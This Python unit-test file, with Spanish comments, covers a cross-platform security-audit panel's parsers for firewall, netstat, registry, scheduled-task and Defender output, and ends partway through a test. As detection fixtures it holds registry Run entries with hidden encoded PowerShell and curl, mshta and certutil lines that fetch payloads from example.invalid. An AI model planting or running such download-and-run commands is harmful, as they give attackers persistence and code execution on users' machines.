"""Pruebas unitarias y de seguridad multiplataforma (Linux + Windows).

Ejecutar con:
  python3 -m unittest discover -s tests -v
"""
from __future__ import annotations

import http.client
import io
import json
import os
import re
import shutil
import socket
import stat
import subprocess
import sys
import tempfile
import time
import unittest
from pathlib import Path
from unittest import mock

REPO_ROOT = Path(__file__).resolve().parent.parent
SRC_DIR = REPO_ROOT / "src"
if str(SRC_DIR) not in sys.path:
    sys.path.insert(0, str(SRC_DIR))

from collectors import common, linux, windows  # noqa: E402
import panel  # noqa: E402


class FakeWinregHandle:
    def __init__(self, values: list[tuple[str, str, int]]) -> None:
        self.values = values

    def __enter__(self) -> "FakeWinregHandle":
        return self

    def __exit__(self, *_exc: object) -> None:
        return None


class FakeWinregModule:
    HKEY_CURRENT_USER = 1
    HKEY_LOCAL_MACHINE = 2
    KEY_READ = 0x20019

    def __init__(self, tree: dict[tuple[int, str], list[tuple[str, str, int]]]) -> None:
        self.tree = tree
        self.opened_flags: list[int] = []

    def OpenKey(self, hive: int, subkey: str, _reserved: int, access: int) -> FakeWinregHandle:
        self.opened_flags.append(access)
        key = (hive, subkey)
        if key not in self.tree:
            raise FileNotFoundError(subkey)
        return FakeWinregHandle(self.tree[key])

    def EnumValue(self, handle: FakeWinregHandle, index: int) -> tuple[str, str, int]:
        if index >= len(handle.values):
            raise OSError("No more data")
        return handle.values[index]


class TestCommonCrossPlatform(unittest.TestCase):
    def test_native_paths_linux_and_windows(self) -> None:
        with mock.patch.dict(os.environ, {"LOCALAPPDATA": r"C:\Users\tester\AppData\Local"}, clear=False):
            os.environ.pop("LINUX_AUDIT_DIR", None)
            win_base = common.default_baseline_path("/home/tester", for_windows=True)
            win_out = common.default_output_dir("/home/tester", for_windows=True)
            self.assertTrue(win_base.endswith(os.path.join("linux-audit-panel", "baseline.json")))
            self.assertIn("AppData", win_base)
            self.assertTrue(win_out.endswith(os.path.join("linux-audit-panel", "reports")))

            lin_base = common.default_baseline_path("/home/tester", for_windows=False)
            lin_out = common.default_output_dir("/home/tester", for_windows=False)
            self.assertEqual(lin_base, os.path.join("/home/tester", ".config", "linux-audit-panel", "baseline.json"))
            self.assertEqual(lin_out, os.path.join("/home/tester", ".local", "share", "linux-audit-panel"))

    def test_score_matches_all_demo_snapshots(self) -> None:
        demo = json.loads((REPO_ROOT / "web" / "demo-data.json").read_text(encoding="utf-8"))
        self.assertIn("platforms", demo)
        # Windows tiene una instantánea extra: equipo recién instalado sin línea base.
        for os_key, expected_count in (("linux", 6), ("windows", 7)):
            snaps = demo["platforms"][os_key]
            self.assertEqual(len(snaps), expected_count, f"Se esperaban {expected_count} snapshots en {os_key}")
            for snap in snaps:
                d = snap["data"]
                self.assertEqual(d["os"], os_key)
                self.assertIn("os_detail", d)
                expected_score = common.compute_health_score(
                    d["findings"], d["skipped"], d["errors"]
                )
                self.assertEqual(
                    d["score"],
                    expected_score,
                    f"Score inconsistente en {snap['file']}: {d['score']} != {expected_score}",
                )


class TestWindowsCollector(unittest.TestCase):
    def test_netsh_profiles_english_and_spanish(self) -> None:
        en_out = """
Domain Profile Settings:
----------------------------------------------------------------------
State                                 ON
Firewall Policy                       BlockInbound,AllowOutbound

Private Profile Settings:
----------------------------------------------------------------------
State                                 ON
Firewall Policy                       BlockInbound,AllowOutbound

Public Profile Settings:
----------------------------------------------------------------------
State                                 OFF
Firewall Policy                       BlockInbound,AllowOutbound
"""
        fw_en = windows.parse_netsh_profiles(en_out, "ok")
        self.assertTrue(fw_en["checked"])
        self.assertEqual(fw_en["status"], "partial")
        self.assertEqual([p["state"] for p in fw_en["profiles"]], ["on", "on", "off"])
        self.assertEqual(fw_en["defaults"]["incoming"], "deny")
        self.assertEqual(fw_en["defaults"]["outgoing"], "allow")

        es_out = """
Configuración del perfil de dominio:
----------------------------------------------------------------------
Estado                                ACTIVADO
Directiva de firewall                 Bloquear entrada,Permitir salida

Configuración del perfil privado:
----------------------------------------------------------------------
Estado                                ACTIVADO
Directiva de firewall                 Bloquear entrada,Permitir salida

Configuración del perfil público:
----------------------------------------------------------------------
Estado                                ACTIVADO
Directiva de firewall                 Bloquear entrada,Permitir salida
"""
        fw_es = windows.parse_netsh_profiles(es_out, "ok")
        self.assertTrue(fw_es["checked"])
        self.assertEqual(fw_es["status"], "active")
        self.assertEqual([p["state"] for p in fw_es["profiles"]], ["on", "on", "on"])
        self.assertEqual(fw_es["defaults"]["incoming"], "deny")
        self.assertEqual(fw_es["defaults"]["outgoing"], "allow")

    def test_netsh_profiles_spanish_activar_desactivar(self) -> None:
        # Formato real de netsh en Windows en español: el estado sale como ACTIVAR/DESACTIVAR.
        es_out = """
Configuración de Perfil de dominio:
----------------------------------------------------------------------
Estado                                ACTIVAR
Directiva de firewall                 BlockInbound,AllowOutbound

Configuración de Perfil privado:
----------------------------------------------------------------------
Estado                                ACTIVAR
Directiva de firewall                 BlockInbound,AllowOutbound

Configuración de Perfil público:
----------------------------------------------------------------------
Estado                                DESACTIVAR
Directiva de firewall                 BlockInbound,AllowOutbound
"""
        fw = windows.parse_netsh_profiles(es_out, "ok")
        self.assertEqual([p["state"] for p in fw["profiles"]], ["on", "on", "off"])
        self.assertEqual(fw["status"], "partial")
        self.assertEqual(fw["source"], "netsh")

        findings = windows.build_findings(
            baseline=common.normalize_baseline({}),
            baseline_meta={"loaded": True, "path": "x"},
            lst=[],
            est=[],
            remote_access={"rdp_listening": False, "ssh_listening": False, "smb_exposed": False, "ports": []},
            firewall=fw,
            defender={"checked": False},
            files_info={"run_entries": [], "autostart": [], "autostart_extra": [], "scheduled_tasks": []},
            updates={"checked": False, "upgradable": None, "list": []},
            skipped=[],
            errors=[],
        )
        self.assertTrue(
            any(f["sev"] == "alta" and "Público" in f["title"] for f in findings),
            "Un perfil DESACTIVAR debe generar la alerta alta de cortafuegos desactivado",
        )

    def test_netsh_profiles_broken_accents(self) -> None:
        # Salida OEM (cp850) decodificada como cp1252 o con caracteres de reemplazo.
        raw = """
Configuraci¢n de Perfil de dominio:
Estado                                ACTIVAR
Configuraci\ufffdn de Perfil privado:
Estado                                ACTIVAR
Configuraci¢n de Perfil p£blico:
Estado                                ACTIVAR
"""
        fw = windows.parse_netsh_profiles(raw, "ok")
        self.assertEqual([p["key"] for p in fw["profiles"]], ["domain", "private", "public"])
        self.assertEqual(fw["status"], "active")

    def test_netsh_profiles_unrecognized_state_is_reported(self) -> None:
        raw = """
Domain Profile Settings:
State                                 ENCENDIDO
Private Profile Settings:
State                                 ENCENDIDO
Public Profile Settings:
State                                 ENCENDIDO
"""
        fw = windows.parse_netsh_profiles(raw, "ok")
        self.assertEqual(fw["status"], "unknown")
        self.assertEqual(fw["profiles"][0]["state"], "unknown")
        self.assertEqual(fw["profiles"][0]["state_raw"], "ENCENDIDO")

        findings = windows.build_findings(
            baseline=common.normalize_baseline({}),
            baseline_meta={"loaded": True, "path": "x"},
            lst=[],
            est=[],
            remote_access={"rdp_listening": False, "ssh_listening": False, "smb_exposed": False, "ports": []},
            firewall=fw,
            defender={"checked": False},
            files_info={"run_entries": [], "autostart": [], "autostart_extra": [], "scheduled_tasks": []},
            updates={"checked": False, "upgradable": None, "list": []},
            skipped=[],
            errors=[],
        )
        unknown = [f for f in findings if f["category"] == "firewall"]
        self.assertEqual(len(unknown), 1)
        self.assertEqual(unknown[0]["sev"], "baja")
        self.assertIn("ENCENDIDO", unknown[0]["msg"])

    def test_powershell_firewall_json(self) -> None:
        # Con propiedades convertidas a texto (nombres de enum, no dependen del idioma).
        raw_list = (
            '[{"Name":"Domain","Enabled":"True","In":"NotConfigured","Out":"NotConfigured"},'
            '{"Name":"Private","Enabled":"True","In":"Block","Out":"Allow"},'
            '{"Name":"Public","Enabled":"False","In":"Block","Out":"Allow"}]'
        )
        fw = windows.parse_ps_firewall_json(raw_list, "ok")
        self.assertTrue(fw["checked"])
        self.assertEqual(fw["source"], "powershell")
        self.assertEqual([p["key"] for p in fw["profiles"]], ["domain", "private", "public"])
        self.assertEqual([p["name"] for p in fw["profiles"]], ["Dominio", "Privado", "Público"])
        self.assertEqual([p["state"] for p in fw["profiles"]], ["on", "on", "off"])
        self.assertEqual(fw["status"], "partial")
        self.assertEqual(fw["defaults"]["incoming"], "deny")
        self.assertEqual(fw["defaults"]["outgoing"], "allow")

        # Valores numéricos (ConvertTo-Json sin conversión) y un único objeto en vez de lista.
        raw_single = '{"Name":"Public","Enabled":1,"In":2,"Out":2}'
        fw1 = windows.parse_ps_firewall_json(raw_single, "ok")
        self.assertEqual(fw1["profiles"][0]["state"], "on")
        self.assertEqual(fw1["profiles"][0]["inbound"], "allow")
        self.assertEqual(fw1["status"], "unknown")  # faltan Dominio y Privado
        self.assertEqual(fw1["defaults"]["incoming"], "allow")

        # Salidas no válidas: sin comprobar, para que se use netsh.
        for bad in (None, "", "no es json", '[{"ProcessName":"msedge","Id":1}]'):
            self.assertFalse(windows.parse_ps_firewall_json(bad, "ok")["checked"], bad)
        self.assertFalse(windows.parse_ps_firewall_json(raw_list, "error")["checked"])

    def test_collect_firewall_prefers_powershell_and_falls_back_to_netsh(self) -> None:
        ps_ok = '[{"Name":"Domain","Enabled":"True","In":"Block","Out":"Allow"}]'
        netsh_es = "Configuración de Perfil de dominio:\nEstado                                DESACTIVAR\n"

        class FakeRunner:
            def __init__(self, ps_out: tuple[str | None, str]) -> None:
                self.ps_out = ps_out
                self.calls: list[str] = []

            def run(self, argv: list[str], **_kw: object) -> tuple[str | None, str]:
                self.calls.append(argv[0])
                if argv[0] == "powershell":
                    return self.ps_out
                if "allprofiles" in argv:
                    return netsh_es, "ok"
                return "", "ok"

        r1 = FakeRunner((ps_ok, "ok"))
        fw1 = windows.collect_firewall(r1)
        self.assertEqual(fw1["source"], "powershell")
        self.assertEqual(fw1["status"], "unknown")  # faltan Dominio y Privado

        r2 = FakeRunner((None, "skipped"))
        fw2 = windows.collect_firewall(r2)
        self.assertEqual(fw2["source"], "netsh")
        self.assertEqual(fw2["status"], "inactive")

    def test_collect_firewall_powershell_failure_is_not_a_skip_when_netsh_works(self) -> None:
        # Con el WindowsRunner real: si PowerShell falla pero netsh responde, el
        # informe no debe quedar «PARCIAL» ni con el índice limitado a 88.
        netsh_es = (
            "Configuración de Perfil de dominio:\nEstado                                ACTIVAR\n"
            "Configuración de Perfil privado:\nEstado                                ACTIVAR\n"
            "Configuración de Perfil público:\nEstado                                ACTIVAR\n"
        )

        def fake_subprocess_run(argv: list[str], **_kw: object) -> subprocess.CompletedProcess:
            if argv[0] == "powershell":
                return subprocess.CompletedProcess(argv, 1, "", "Acceso denegado.")
            if "allprofiles" in argv:
                return subprocess.CompletedProcess(argv, 0, netsh_es, "")
            return subprocess.CompletedProcess(argv, 0, "", "")

        runner = windows.WindowsRunner(is_admin=False)
        with mock.patch.object(windows.subprocess, "run", fake_subprocess_run):
            fw = windows.collect_firewall(runner)
        self.assertEqual(fw["status"], "active")
        self.assertEqual(runner.skipped, [])
        self.assertEqual(runner.errors, [])

    def test_collect_firewall_keeps_powershell_when_netsh_is_worse(self) -> None:
        # PowerShell ve un perfil apagado y otro sin reconocer; netsh no aporta perfiles.
        ps_partial = (
            '[{"Name":"Domain","Enabled":"False","In":"Block","Out":"Allow"},'
            '{"Name":"Private","Enabled":"Raro","In":"Block","Out":"Allow"}]'
        )

        class FakeRunner:
            def run(self, argv: list[str], **_kw: object) -> tuple[str | None, str]:
                if argv[0] == "powershell":
                    return ps_partial, "ok"
                return "Salida sin perfiles\n", "ok"

        fw = windows.collect_firewall(FakeRunner())
        self.assertEqual(fw["source"], "powershell")
        self.assertEqual(fw["status"], "partial")
        self.assertEqual(fw["profiles"][0]["state"], "off")

    def test_netsh_inbound_rules_en_and_es(self) -> None:
        rules_raw = """
Rule Name:                            Remote Desktop - User Mode (TCP-In)
----------------------------------------------------------------------
Enabled:                              Yes
Direction:                            In
Profiles:                             Private
Action:                               Allow
Protocol:                             TCP
LocalPort:                            3389
RemoteIP:                             Any

Nombre de regla:                      Regla deshabilitada
----------------------------------------------------------------------
Habilitada:                           No
Dirección:                            Entrada
Perfiles:                             Privado
Acción:                               Permitir
Protocolo:                            TCP
Puerto local:                         8080
IP remota:                            Cualquiera

Nombre de regla:                      mDNS local
----------------------------------------------------------------------
Habilitada:                           Sí
Dirección:                            Entrada
Perfiles:                             Privado
Acción:                               Permitir
Protocolo:                            UDP
Puerto local:                         5353
IP remota:                            LocalSubnet
"""
        rules, total = windows.parse_netsh_inbound_rules(rules_raw)
        self.assertEqual(total, 2)
        self.assertEqual(rules[0]["to"], "3389/TCP")
        self.assertEqual(rules[1]["to"], "5353/UDP")

    def test_tasklist_and_netstat_en_es_remote_ports(self) -> None:
        tl = (
            '"svchost.exe","1412","Services","0","24,512 K"\n'
            '"msedge.exe","4120","Console","1","245.120 KB"\n'
            '"node.exe","9412","Console","1","120,000 K"\n'
        )
        pid_map, tl_rows = windows.parse_tasklist_csv(tl)
        self.assertEqual(pid_map[1412], "svchost.exe")
        self.assertEqual(pid_map[4120], "msedge.exe")
        self.assertEqual(len(tl_rows), 3)

        ns = """
Active Connections

  Proto  Local Address          Foreign Address        State           PID
  TCP    0.0.0.0:3389           0.0.0.0:0              LISTENING       1412
  TCP    0.0.0.0:445            0.0.0.0:0              ESCUCHANDO      4
  TCP    [::]:22                [::]:0                 LISTENING       1412
  TCP    127.0.0.1:8765         0.0.0.0:0              LISTENING       9412
  TCP    192.168.1.50:54000     203.0.113.10:443       ESTABLISHED     4120
  TCP    192.168.1.50:54001     198.51.100.24:443      ESTABLECIDO     9412
  UDP    0.0.0.0:5353           *:*                                    4120
"""
        base = common.normalize_baseline({})
        lst, est = windows.parse_netstat_ano(ns, pid_map, base, panel_port=8765)
        assert lst is not None and est is not None
        remote = windows.build_remote_access_summary(lst)
        self.assertTrue(remote["rdp_listening"])
        self.assertTrue(remote["ssh_listening"])
        self.assertTrue(remote["smb_exposed"])
        # Panel port 8765 local should be expected
        p8765 = [r for r in lst if r["port"] == 8765][0]
        self.assertTrue(p8765["expected"])
        # Browser msedge:443 is known, node:443 to TEST-NET IP is unusual
        edge_conn = [c for c in est if c["proc"] == "msedge.exe"][0]
        node_conn = [c for c in est if c["proc"] == "node.exe"][0]
        self.assertTrue(edge_conn["known"])
        self.assertFalse(node_conn["known"])

    def test_registry_run_suspicious_detection_readonly(self) -> None:
        fake_reg = FakeWinregModule(
            {
                (FakeWinregModule.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run"): [
                    ("BadPS", "powershell.exe -w hidden -enc SQBFAFgA", 1),
                    ("BadCmd", "cmd.exe /c curl https://example.invalid/a.bat > %TEMP%\\a.bat", 1),
                    ("BadMshta", "mshta.exe http://example.invalid/x.hta", 1),
                    ("BadCert", "certutil.exe -urlcache -f http://example.invalid/p.exe %TEMP%\\p.exe", 1),
                    ("BenignNew", r'"C:\Program Files\MyApp\app.exe" --tray', 1),
                ],
                (FakeWinregModule.HKEY_LOCAL_MACHINE, r"Software\Microsoft\Windows\CurrentVersion\Run"): [
                    ("SecurityHealth", r"%windir%\system32\SecurityHealthSystray.exe", 1),
                ],
            }
        )
        base = common.normalize_baseline({})
        entries = windows.collect_registry_run_entries(base, winreg_module=fake_reg)
        # Verify strictly KEY_READ was used
        self.assertTrue(all(flag == FakeWinregModule.KEY_READ for flag in fake_reg.opened_flags))
        by_name = {e["name"]: e for e in entries}
        for sus in ("BadPS", "BadCmd", "BadMshta", "BadCert"):
            self.assertTrue(by_name[sus]["suspicious"], f"{sus} debía marcarse sospechosa")
        self.assertFalse(by_name["BenignNew"]["suspicious"])
        self.assertFalse(by_name["BenignNew"]["known"])
        self.assertTrue(by_name["SecurityHealth"]["known"])

    def test_schtasks_csv_en_and_es(self) -> None:
        csv_es = (
            '"Nombre de tarea","Estado","Tarea que se ejecutará","Autor","Ejecutar como usuario"\n'
            '"\\Microsoft\\Windows\\UpdateOrchestrator\\Schedule","Listo","usoclient.exe","Microsoft","SYSTEM"\n'
            '"\\UserTools\\DisabledJob","Deshabilitado","C:\\tools\\old.exe","auditor","auditor"\n'
            '"\\UserTools\\SuspiciousJob","Listo","wscript.exe C:\\Users\\auditor\\AppData\\Local\\Temp\\run.vbs","auditor","auditor"\n'
            '"\\UserTools\\SuspiciousJob","Listo","wscript.exe C:\\Users\\auditor\\AppData\\Local\\Temp\\run.vbs","auditor","auditor"\n'
            '"\\UserTools\\NightlyBackup","Listo","C:\\Tools\\backup.exe","auditor","auditor"\n'
        )
        base = common.normalize_baseline({"windows_scheduled_tasks": ["\\UserTools\\NightlyBackup"]})
        tasks, total = windows.parse_schtasks_csv(csv_es, base)
        self.assertEqual(total, 2)
        by_name = {t["name"]: t for t in tasks}
        self.assertIn("\\UserTools\\SuspiciousJob", by_name)
        self.assertTrue(by_name["\\UserTools\\SuspiciousJob"]["suspicious"])
        self.assertIn("\\UserTools\\NightlyBackup", by_name)
        self.assertTrue(by_name["\\UserTools\\NightlyBackup"]["known"])

    def test_defender_and_winget_parsers(self) -> None:
        def_json = '{"AntivirusEnabled":true,"RealTimeProtectionEnabled":false,"AMServiceEnabled":true,"AntivirusSignatureAge":10,"QuickScanAge":3}'
        df = windows.parse_defender_json(def_json, "ok")
        self.assertTrue(df["checked"])
        self.assertFalse(df["realtime_enabled"])
        self.assertEqual(df["signature_age_days"], 10)

        wg_raw = (
            "   - \r\n"
            "Name                 Id                         Version   Available  Source\r\n"
            "---------------------------------------------------------------------------\r\n"
            "Visual Studio Code   Microsoft.VisualStudioCode 1.97.2    1.98.0     winget\r\n"
            "7-Zip                7zip.7zip                  24.08     24.09      winget\r\n"
            "2 actualizaciones disponibles.\r\n"
        )
        wg = windows.parse_winget_upgrade(wg_raw, "ok")
        self.assertTrue(wg["checked"])
        self.assertEqual(wg["upgradable"], 2)
        self.assertEqual(wg["list"][0]["name"], "Visual Studio Code")
        self.assertEqual(wg["list"][1]["new_version"], "24.09")

    def test_windows_findings_and_score(self) -> None:
        base = common.normalize_baseline({})
        findings = windows.build_findings(
            baseline=base,
            baseline_meta={"path": "x", "loaded": True, "source": "file"},
            lst=[],
            est=[],
            remote_access={
                "rdp_listening": True,
                "ssh_listening": False,
                "smb_exposed": False,
                "ports": [
                    {"port": 3389, "name": "RDP", "listening": True, "exposed_network": True, "addr": "0.0.0.0", "proc": "svchost.exe"},
                ],
            },
            firewall={
                "checked": True,
                "status": "partial",
                "profiles": [{"name": "Público", "state": "off"}],
                "defaults": {"incoming": "deny", "outgoing": "allow"},
            },
            defender={"checked": True, "antivirus_enabled": True, "realtime_enabled": False, "signature_age_days": 0},
            files_info={
                "run_entries": [
                    {"hive": "HKCU", "key": "Run", "name": "Evil", "command": "mshta http://x", "suspicious": True, "known": False}
                ],
                "autostart": [],
                "autostart_extra": [],
                "scheduled_tasks": [],
            },
            updates={"checked": False, "upgradable": None, "list": []},
            skipped=["winget upgrade (no disponible)"],
            errors=[],
        )
        altas = [f for f in findings if f["sev"] == "alta"]
        self.assertEqual(len(altas), 4)
        self.assertEqual(common.compute_status(findings, ["winget"], []), "URGENTE")

    def test_windows_run_audit_end_to_end_mocked(self) -> None:
        tmp = Path(tempfile.mkdtemp(prefix="lap-win-ut-"))
        try:
            odir = tmp / "reports"
            bpath = tmp / "baseline.json"
            bpath.write_text(json.dumps({"windows_run_entries": ["SecurityHealth"]}), encoding="utf-8")

            def fake_run(self_runner: windows.WindowsRunner, argv: list[str], **kwargs: object) -> tuple[str | None, str]:
                cmd0 = argv[0].lower()
                if cmd0 == "tasklist":
                    return '"msedge.exe","4120","Console","1","128,000 K"\n', "ok"
                if cmd0 == "netstat":
                    return (
                        "  TCP    0.0.0.0:3389           0.0.0.0:0              LISTENING       4\n"
                        "  TCP    192.168.1.10:50000     203.0.113.10:443       ESTABLISHED     4120\n"
                    ), "ok"
                if cmd0 == "sc":
                    return "SERVICE_NAME: Dhcp\nSERVICE_NAME: Dnscache\n", "ok"
                if cmd0 == "netsh" and "allprofiles" in argv:
                    return (
                        "Configuración del perfil de dominio:\nEstado                                ACTIVADO\n"
                        "Directiva de firewall                 Bloquear entrada,Permitir salida\n"
                        "Configuración del perfil privado:\nEstado                                ACTIVADO\n"
                        "Directiva de firewall                 Bloquear entrada,Permitir salida\n"
                        "Configuración del perfil público:\nEstado                                ACTIVADO\n"
                        "Directiva de firewall                 Bloquear entrada,Permitir salida\n"
                    ), "ok"
                if cmd0 == "netsh":
                    return "", "ok"
                if cmd0 == "powershell" and any("Get-MpComputerStatus" in a for a in argv):
                    return '{"AntivirusEnabled":true,"RealTimeProtectionEnabled":true,"AMServiceEnabled":true,"AntivirusSignatureAge":0,"QuickScanAge":1}', "ok"
                if cmd0 == "powershell":
                    return '[{"ProcessName":"msedge","Id":4120,"CPU":12.5,"WorkingSet64":134217728}]', "ok"
                if cmd0 == "schtasks":
                    return '"TaskName","Status","Task To Run","Author","Run As User"\n', "ok"
                return None, "skipped"

            with (
                mock.patch.object(windows.WindowsRunner, "run", fake_run),
                mock.patch.object(windows, "collect_registry_run_entries", return_value=[]),
                mock.patch.object(windows, "collect_startup_folder", return_value=([], [])),
                mock.patch.object(windows.shutil, "which", return_value=None),
            ):
                rc = windows.run_audit(baseline_path=str(bpath), output_dir=str(odir), panel_port=8765)
            self.assertEqual(rc, 0)
            rep = json.loads((odir / "latest.json").read_text(encoding="utf-8"))
            self.assertEqual(rep["os"], "windows")
            self.assertIn("os_detail", rep)
            self.assertEqual(rep["status"], "URGENTE")
            self.assertEqual(
                rep["score"],
                common.compute_health_score(rep["findings"], rep["skipped"], rep["errors"]),
            )
            self.assertTrue(rep["remote_access"]["rdp_listening"])
            # winget es opcional: sin --check-updates ni se ejecuta ni cuenta como omisión.
            self.assertFalse(any("winget" in s for s in rep["skipped"]))
            self.assertFalse(rep["updates"]["checked"])
            self.assertTrue(rep["updates"]["optional"])
            self.assertEqual(rep["firewall"]["status"], "active")
            self.assertTrue(rep["defender"]["realtime_enabled"])
        finally:
            shutil.rmtree(tmp, ignore_errors=True)


WIN11_FRESH_TASKLIST = (
    '"svchost.exe","1100","Services","0","20,000 K"\n'
    '"svchost.exe","1300","Services","0","12,000 K"\n'
    '"svchost.exe","2200","Services","0","9,000 K"\n'
    '"lsass.exe","900","Services","0","18,000 K"\n'
    '"wininit.exe","800","Services","0","6,000 K"\n'
    '"services.exe","880","Services","0","9,000 K"\n'
    '"spoolsv.exe","3100","Services","0","11,000 K"\n'
    '"msedge.exe","4120","Console","1","128,000 K"\n'
)

# netstat -ano de un Windows 11 recién instalado (IPv4 + IPv6, cortafuegos activo).
WIN11_FRESH_NETSTAT = """
Conexiones activas

  Proto  Dirección local          Dirección remota        Estado           PID
  TCP    0.0.0.0:135            0.0.0.0:0              ESCUCHANDO       1100
  TCP    0.0.0.0:445            0.0.0.0:0              ESCUCHANDO       4
  TCP    0.0.0.0:5040           0.0.0.0:0              ESCUCHANDO       2200
  TCP    0.0.0.0:7680           0.0.0.0:0              ESCUCHANDO       2200
  TCP    0.0.0.0:49664          0.0.0.0:0              ESCUCHANDO       900
  TCP    0.0.0.0:49665          0.0.0.0:0              ESCUCHANDO       800
  TCP    0.0.0.0:49666          0.0.0.0:0              ESCUCHANDO       1300
  TCP    0.0.0.0:49667          0.0.0.0:0              ESCUCHANDO       3100
  TCP    0.0.0.0:49668          0.0.0.0:0              ESCUCHANDO       880
  TCP    192.168.1.50:139       0.0.0.0:0              ESCUCHANDO       4
  TCP    [::]:135               [::]:0                 ESCUCHANDO       1100
  TCP    [::]:445               [::]:0                 ESCUCHANDO       4
  TCP    [::]:49664             [::]:0                 ESCUCHANDO       900
  TCP    [::]:49665             [::]:0                 ESCUCHANDO       800
  TCP    [::]:49666             [::]:0                 ESCUCHANDO       1300
  TCP    [::]:49667             [::]:0                 ESCUCHANDO       3100
  TCP    [::]:49668             [::]:0                 ESCUCHANDO       880
  UDP    0.0.0.0:123            *:*                                    1300
  UDP    0.0.0.0:5050           *:*                                    2200
  UDP    0.0.0.0:5353           *:*                                    1300
  UDP    0.0.0.0:5353           *:*                                    4120
  UDP    0.0.0.0:5355           *:*                                    1300
  UDP    0.0.0.0:54321          *:*                                    1300
  UDP    127.0.0.1:1900         *:*                                    2200
  UDP    192.168.1.50:137       *:*                                    4
  UDP    192.168.1.50:138       *:*                                    4
  UDP    192.168.1.50:1900      *:*                                    2200
  UDP    [::]:123               *:*                                    1300
  UDP    [::]:3702              *:*                                    2200
  UDP    [::]:5353              *:*                                    1300
  UDP    [::]:5355              *:*                                    1300
  UDP    [fe80::1%12]:1900      *:*                                    2200
"""

ACTIVE_FIREWALL = {
    "checked": True,
    "source": "powershell",
    "status": "active",
    "profiles": [
        {"key": k, "name": n, "state": "on", "state_raw": "True", "inbound": "deny", "outbound": "allow"}
        for k, n in (("domain", "Dominio"), ("private", "Privado"), ("public", "Público"))
    ],
    "defaults": {"incoming": "deny", "outgoing": "allow", "raw": ""},
}


def _win_findings(
    netstat: str,
    tasklist: str = WIN11_FRESH_TASKLIST,
    baseline_raw: dict | None = None,
    firewall: dict | None = None,
) -> tuple[list[dict], list[dict]]:
    pid_map, _ = windows.parse_tasklist_csv(tasklist)
    base = common.normalize_baseline(baseline_raw or {})
    lst, est = windows.parse_netstat_ano(netstat, pid_map, base, panel_port=8765)
    findings = windows.build_findings(
        baseline=base,
        baseline_meta={
            "loaded": baseline_raw is not None,
            "path": "x",
            "explicit_keys": sorted(baseline_raw or {}),
        },
        lst=lst,
        est=est,
        remote_access=windows.build_remote_access_summary(lst),
        firewall=firewall or ACTIVE_FIREWALL,
        defender={"checked": False},
        files_info={"run_entries": [], "autostart": [], "autostart_extra": [], "scheduled_tasks": []},
        updates={"checked": False, "upgradable": None, "list": []},
        skipped=[],
        errors=[],
    )
    return findings, lst or []


class TestWindowsNativePorts(unittest.TestCase):
    def test_fresh_windows_without_baseline_scores_well(self) -> None:
        findings, lst = _win_findings(WIN11_FRESH_NETSTAT)
        altas = [f for f in findings if f["sev"] == "alta"]
        self.assertEqual(altas, [], [f["title"] for f in altas])
        score = common.compute_health_score(findings, [], [])
        self.assertGreaterEqual(score, 80)

        native = [f for f in findings if f["title"].startswith("Servicios de red nativos de Windows")]
        self.assertEqual(len(native), 1)
        self.assertEqual(native[0]["sev"], "info")

        smb = [f for f in findings if "SMB" in f["title"]]
        self.assertEqual(len(smb), 1)
        self.assertEqual(smb[0]["sev"], "baja")

        p135 = [r for r in lst if r["port"] == 135]
        self.assertTrue(all(r["expected"] and r["system"] == "system" for r in p135))

    def test_system_port_served_by_other_process_is_high(self) -> None:
        ns = "  TCP    0.0.0.0:135            0.0.0.0:0              LISTENING       6666\n"
        tl = WIN11_FRESH_TASKLIST + '"notsvchost.exe","6666","Console","1","5,000 K"\n'
        findings, _ = _win_findings(ns, tl)
        altas = [f for f in findings if f["sev"] == "alta"]
        self.assertEqual(len(altas), 1)
        self.assertIn("proceso inesperado", altas[0]["title"])
        self.assertIn("notsvchost.exe", altas[0]["msg"])

        # Aunque la línea base acepte el puerto, un impostor sigue siendo alta.
        findings_b, _ = _win_findings(ns, tl, baseline_raw={"expected_public_tcp_ports": [135]})
        self.assertEqual(len([f for f in findings_b if f["sev"] == "alta"]), 1)

    def test_system_port_without_known_process_is_low(self) -> None:
        ns = "  TCP    0.0.0.0:49670          0.0.0.0:0              LISTENING       7777\n"
        findings, lst = _win_findings(ns)
        self.assertEqual(lst[0]["system"], "unverified")
        net = [f for f in findings if f["category"] == "red"]
        self.assertEqual(len(net), 1)
        self.assertEqual(net[0]["sev"], "baja")

    def test_ipv4_and_ipv6_rows_are_one_finding(self) -> None:
        ns = (
            "  TCP    0.0.0.0:8080           0.0.0.0:0              LISTENING       4120\n"
            "  TCP    [::]:8080              [::]:0                 LISTENING       4120\n"
        )
        findings, _ = _win_findings(ns)
        altas = [f for f in findings if f["sev"] == "alta"]
        self.assertEqual(len(altas), 1)
        self.assertIn("0.0.0.0", altas[0]["msg"])
        self.assertIn("[::]", altas[0]["msg"])

    def test_smb_severity_depends_on_firewall(self) -> None:
        ns = "  TCP    0.0.0.0:445            0.0.0.0:0              LISTENING       4\n"
        fw_off = json.loads(json.dumps(ACTIVE_FIREWALL))
        fw_off["status"] = "partial"
        fw_off["profiles"][2]["state"] = "off"
        findings, _ = _win_findings(ns, firewall=fw_off)
        smb = [f for f in findings if "SMB" in f["title"]]
        self.assertEqual([f["sev"] for f in smb], ["media"])

        # Con línea base propia que pide SMB desactivado, sigue siendo alta.
        findings_b, _ = _win_findings(ns, baseline_raw={"expect_smb_disabled": True})
        smb_b = [f for f in findings_b if "SMB" in f["title"]]
        self.assertEqual([f["sev"] for f in smb_b], ["alta"])


class TestWindowsSharedPorts(unittest.TestCase):
    """Puertos que Windows usa pero que también abren programas normales."""

    def test_third_party_on_dynamic_rpc_range_is_not_impostor(self) -> None:
        ns = "  TCP    0.0.0.0:49675          0.0.0.0:0              LISTENING       8100\n"
        tl = WIN11_FRESH_TASKLIST + '"steam.exe","8100","Console","1","50,000 K"\n'
        findings, lst = _win_findings(ns, tl)
        self.assertIsNone(lst[0]["system"])
        self.assertFalse(any("proceso inesperado" in f["title"] for f in findings))
        # Se puede aceptar por proceso en la línea base (puertos dinámicos).
        findings_b, _ = _win_findings(ns, tl, baseline_raw={"expected_public_tcp_processes": ["steam.exe"]})
        self.assertEqual([f for f in findings_b if f["sev"] == "alta"], [])

    def test_process_exemption_only_applies_to_dynamic_ports(self) -> None:
        ns = "  TCP    0.0.0.0:8080           0.0.0.0:0              LISTENING       8100\n"
        tl = WIN11_FRESH_TASKLIST + '"steam.exe","8100","Console","1","50,000 K"\n'
